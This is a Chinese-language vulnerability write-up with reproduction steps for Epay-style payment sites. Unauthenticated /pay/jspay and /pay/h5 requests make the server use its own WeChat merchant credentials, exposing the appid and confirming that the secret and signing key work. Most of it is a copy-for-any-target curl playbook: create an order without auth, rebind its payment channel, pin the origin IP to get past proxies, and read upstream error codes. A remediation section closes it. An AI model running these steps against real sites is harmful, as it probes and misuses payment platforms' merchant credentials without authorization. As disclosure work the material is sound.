# Epay /pay/{jspay,h5}/{trade_no}/：零鉴权以平台自有微信商户身份发起 OAuth 与统一下单，回吐 appid 与微信上游错误原文

## 0. 一句话结论

仅凭一个**真实存在的 19 位 `trade_no`**（零 Cookie、零凭据、零签名、零参数），即可让服务端用它自己配置的微信商户凭证发起两次真实上游调用：

| 请求 | 服务端动作 | 回吐判据 |
|---|---|---|
| `GET /pay/jspay/<trade_no>/` | 302 到 `open.weixin.qq.com/connect/oauth2/authorize`，用服务端自有 **appid** 发起授权 | `Location` 里完整回吐 **appid** |
| `GET /pay/jspay/<trade_no>/?code=<任意串>` | 服务端拿该 appid + **secret** 去调微信 `sns/oauth2/access_token` | 上游原文 `[40029]invalid code` |
| `GET /pay/h5/<trade_no>/` | 服务端用自有 **mch_id + APIv2 密钥**签名调微信统一下单 | 上游原文 `[NOAUTH]商户号该产品权限未开通` |

关键在于**错误码的分层**，它们是可判定的强判据：

- `40029 invalid code` 说明 appid/secret 组合**有效**（密钥错会先报 `40125` / `40013`）。
- `[NOAUTH]商户号该产品权限未开通` 说明**签名已通过**（签名错会先报 `SIGNERROR`，mch_id 错会报 `MCH_ID 参数错误`），只是该商户没开通此产品。

于是：**未回吐 mch_id 数字本体与 prepay_id/paySign，但"平台持有有效微信商户身份 + 可用私钥"已被坐实**，且调用由服务端代发（非攻击者本地）。

## 1. 前置条件

- **一个真实存在且未支付的 19 位 `trade_no`**。本类站可零鉴权自建：
  `GET|POST /user/testpay/init` → `/user/testpay/submit`（money=0.01），或从 `/payment/submit?trade_no=` 的公开收银台取。
  只有真实单号才会进插件执行分支；伪造/不存在的单号落「该订单号不存在」档，是**假阴性**主因。
- **直连源站**：`curl --noproxy '*' --http1.1 --path-as-is --resolve <host>:443:<源站IP>`。
  走平台/本机 mitm 代理会 TLS EOF 或改写响应。
- 零 Cookie / 零凭据 / 零签名；串行 ≥3s；预算 ≤50 发/入口、≤5 分钟。
- 只读：**不要**去完成 code 换 openid 后的后续流程，也不要去真实付款。

## 2. 复现步骤（换目标照抄）

```bash
H='pay.<target>'; IP='<ORIGIN_IP>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 25 --http1.1 --path-as-is --max-redirs 0 --resolve "$H:443:$IP" -A "$UA")
TN='<19 位真实 trade_no>'
```

### STEP 1 — 先把真实单号绑到微信通道（否则后面全是「通道不存在」档）

```bash
# 绑前基线：通道未选 → 「当前支付通道信息不存在」
curl "${C[@]}" -o /tmp/b0 "https://$H/pay/qrcode/$TN/" ; wc -c /tmp/b0   # 期望 ~1839B

# 零鉴权把订单通道写成 typeid=2(wxpay)
curl "${C[@]}" -o /tmp/b1 "https://$H/payment/submit?typeid=2&trade_no=$TN&retry=1"
# 期望 200，正文 <script>window.location.replace('/pay/qrcode/<TN>/');</script>

# 绑后回读：通道已落库
curl "${C[@]}" -o /tmp/b2 "https://$H/pay/qrcode/$TN/" ; wc -c /tmp/b2   # 期望 ~14810B，含 <title>微信扫码支付</title> + 金额
```

### STEP 2 — 主判据 A：服务端自有用 appid 发起 OAuth（302，`--max-redirs 0` 才能看到）

```bash
curl "${C[@]}" -D - -o /dev/null "https://$H/pay/jspay/$TN"
# 期望 302 / 0B
# Location: https://open.weixin.qq.com/connect/oauth2/authorize?appid=<APPID>
#           &redirect_uri=https%3A%2F%2F<pay-host>%2Fpay%2Fjspay%2F<TN>%2F
#           &response_type=code&scope=snsapi_base&state=STATE#wechat_redirect
```

`Location` 里的 `appid=` 就是**平台自有的微信应用 ID**（不是攻击者的）。

### STEP 3 — 主判据 B：appid + secret 有效（打一个假 code 看上游错码层级）

```bash
curl "${C[@]}" -o /tmp/j1 "https://$H/pay/jspay/$TN/?code=TESTCODE123456"
# 期望 200 / ~1877B：「Openid获取失败 [40029]invalid code, rid: <uuid>」
#   40029 ⇒ code 本身无效，但 appid+secret 组合有效（服务端确实换取了 token 的入口）
#   40125 / 40013 ⇒ secret 或 appid 无效（则本条不成立）
```

### STEP 4 — 主判据 C：mch_id + APIv2 密钥可用（真正调了统一下单）

```bash
curl "${C[@]}" -o /tmp/h1 "https://$H/pay/h5/$TN"
# 期望 200 / ~1929B：「微信支付下单失败！[NOAUTH]商户号该产品权限未开通，请前往商户平台>产品中心检查后重试。」
#   [NOAUTH] ⇒ 签名已通过、请求已到商户产品权限层
#   SIGNERROR ⇒ 签名密钥不对；MCH_ID 参数错误 ⇒ mch_id 不对（两者都推翻本条）
```

### STEP 5 — 方法面标定（确认这三条确实"拿 trade_no 走上游"）

```bash
curl "${C[@]}" -o /tmp/s1 "https://$H/pay/submit/$TN"    # 与 /payment/submit 同字节：仅站内跳转壳，不含微信参数
curl "${C[@]}" -o /tmp/n1 "https://$H/pay/native/$TN"    # 「支付插件方法不存在:native」
curl "${C[@]}" -o /tmp/m1 "https://$H/pay/micropay/$TN"  # 「支付插件方法不存在:micropay」
# 两条"方法不存在"与 /pay/<func>/<小整数>/ 档逐字节同形 ⇒ 证明分发器对未定义的 func 早停，不会走上游
# 反向说明 jspay / h5 是真实存在且会外呼的方法
```

### STEP 6 — 排除"站内二维码冒充微信 code_url"

`/pay/qrcode/<TN>/` 页面里的 `var code_url = 'https://<pay-host>/pay/jspay/<TN>/'` 是**站内 URL 现生成二维码**，不是微信 `code_url`；
整页 grep 无 `prepay_id` / `package` / `paySign` / `timeStamp` / `nonce_str` / `mch_id` ⇒ 未回吐 mch_id 数字本体，也未回吐可付款的 prepay 参数。

## 3. 判据速查

| 观察 | 结论 |
|---|---|
| `/pay/jspay/<TN>/` 302 + `Location` 含 `appid=` | 服务端用**自有**微信 appid 发起 OAuth，appid 已泄露 |
| `?code=` → `[40029]invalid code` | appid+**secret 有效**（服务端真实换取了 openid 入口） |
| `?code=` → `[40125]`/`[40013]` | appid 或 secret 无效 ⇒ 本条**不成立** |
| `/pay/h5/<TN>/` → `[NOAUTH]商户号该产品权限未开通` | mch_id + **APIv2 密钥签名有效**，已真实调用统一下单 |
| `/pay/h5/<TN>/` → `SIGNERROR` / `MCH_ID 参数错误` | 签名密钥 / mch_id 无效 ⇒ 本条**不成立** |
| `/pay/<func>/<TN>/` → `支付插件方法不存在:<func>` | 该方法未定义，不会走上游（阴性对照） |
| `/pay/qrcode/<TN>/` 只是站内 URL 二维码，无 prepay_id/paySign | 未拿到可直接付款的凭据（如实边界） |

## 4. 常见失败原因

- **`该订单号不存在，请返回来源地重新发起请求！`**：`trade_no` 不是真实单，或该单未绑通道。先做 STEP 1。
- **`当前支付通道信息不存在`**：订单存在但 `typeid` 没落库 —— 走 `/payment/submit?typeid=2&trade_no=` 绑定，再回读 `/pay/qrcode/` 确认生效。
- **跟随了 302**：不加 `--max-redirs 0` 会直接看到微信页面或失败页，看不到 `Location` 里的 appid。
- **走代理**：本族直连必需，走 mitm 会 TLS EOF / 响应被改写 ⇒ 全阴性假结论。域名 DNS 坏记录时必须 `--resolve` 钉源站。
- **拿伪造 19 位单号打**：一律落「订单号不存在」档，看起来"什么都没发生"，容易误判为无漏洞。
- **把 `/pay/qrcode/` 里的站内 URL 当微信 code_url**：那是本站现生成的二维码，不是微信返回的。
- **把 `[NOAUTH]` 当成"token 无效"**：这是微信侧的**商户产品权限**层错误，恰恰证明签名已通过，是本条最有力的正向证据。

## 5. 影响与边界

**已达成**
- 零鉴权驱动服务端以**平台自有微信商户身份**发起 OAuth 授权（appid 明文回吐）与统一下单。
- 坐实：微信 **appid + secret 有效**、**mch_id + APIv2 密钥有效**（两条独立的上游错误码分层证据）。
- 任意持有一个真实 `trade_no` 的人都能触发；无需任何账号。

**未达成（如实）**
- 未回吐 `mch_id` 数字本体，也未拿到 `prepay_id` / `package` / `paySign` / `timeStamp` / `nonce_str` ⇒ **不能据此直接构造付款**。
- 未完成 openid 换取（假 code），未触碰任何真实资金动作。

**风险实质**：这是"第三方支付商户凭证的非预期使用 + 凭证存在性泄露"。
它本身不是资金损失，但它把平台持有的微信商户身份（appid/secret/mch_id/APIv2 密钥四件套的可用性）暴露给任意匿名者，
并对上游产生可被风控记录的真实调用；配合其它面（通道枚举、订单读取）可形成完整打击面。

**修复建议**：`jspay`/`h5` 分支加订单归属/支付状态校验，非本人订单或已支付订单直接早停；上游错误原文不落地到响应体；
appid 由服务端拼装而非回吐到 `Location`；对 `trade_no` 做不可枚举化 + 限速。

**脱敏说明**：正文中 appid、trade_no、源站 IP、上游 rid 均已替换为占位符。